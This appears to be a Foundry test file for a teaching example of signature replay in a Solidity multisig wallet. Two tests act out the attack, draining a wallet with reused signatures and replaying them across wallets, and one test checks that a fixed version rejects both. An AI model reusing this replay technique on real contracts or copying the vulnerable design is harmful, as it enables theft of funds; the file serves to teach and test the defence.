// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {MultiSigWallet, MultiSigWalletFixed} from "../src/SignatureReplay.sol";

contract SignatureReplayTest is Test {
    uint256 pk0 = 0xA11CE;
    uint256 pk1 = 0xB0B;
    address[2] owners;
    address eve = makeAddr("eve");

    function setUp() public {
        owners = [vm.addr(pk0), vm.addr(pk1)];
    }

    function _sign(uint256 pk, bytes32 txHash) internal pure returns (bytes memory) {
        bytes32 ethSigned = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", txHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, ethSigned);
        return abi.encodePacked(r, s, v);
    }

    function test_SameSignaturesReplayed() public {
        MultiSigWallet wallet = new MultiSigWallet{value: 10 ether}(owners);

        bytes32 txHash = wallet.getTxHash(eve, 1 ether);
        bytes[2] memory sigs = [_sign(pk0, txHash), _sign(pk1, txHash)];

        // Owners approved ONE payment of 1 ETH. Eve replays it until the wallet is empty.
        for (uint256 i = 0; i < 10; i++) {
            wallet.transfer(eve, 1 ether, sigs);
        }
        assertEq(eve.balance, 10 ether);
    }

    function test_CrossWalletReplay() public {
        MultiSigWallet walletA = new MultiSigWallet{value: 1 ether}(owners);
        MultiSigWallet walletB = new MultiSigWallet{value: 1 ether}(owners);

        bytes32 txHash = walletA.getTxHash(eve, 1 ether);
        bytes[2] memory sigs = [_sign(pk0, txHash), _sign(pk1, txHash)];

        walletA.transfer(eve, 1 ether, sigs);
        walletB.transfer(eve, 1 ether, sigs); // signatures meant for A also work on B
        assertEq(eve.balance, 2 ether);
    }

    function test_FixedWalletRejectsReplay() public {
        MultiSigWalletFixed wallet = new MultiSigWalletFixed{value: 10 ether}(owners);
        MultiSigWalletFixed other = new MultiSigWalletFixed{value: 10 ether}(owners);

        bytes32 txHash = wallet.getTxHash(eve, 1 ether, 0);
        bytes[2] memory sigs = [_sign(pk0, txHash), _sign(pk1, txHash)];

        wallet.transfer(eve, 1 ether, 0, sigs);

        vm.expectRevert("Tx already executed");
        wallet.transfer(eve, 1 ether, 0, sigs);

        vm.expectRevert("Invalid sig"); // hash includes address(this)
        other.transfer(eve, 1 ether, 0, sigs);

        assertEq(eve.balance, 1 ether);
    }
}
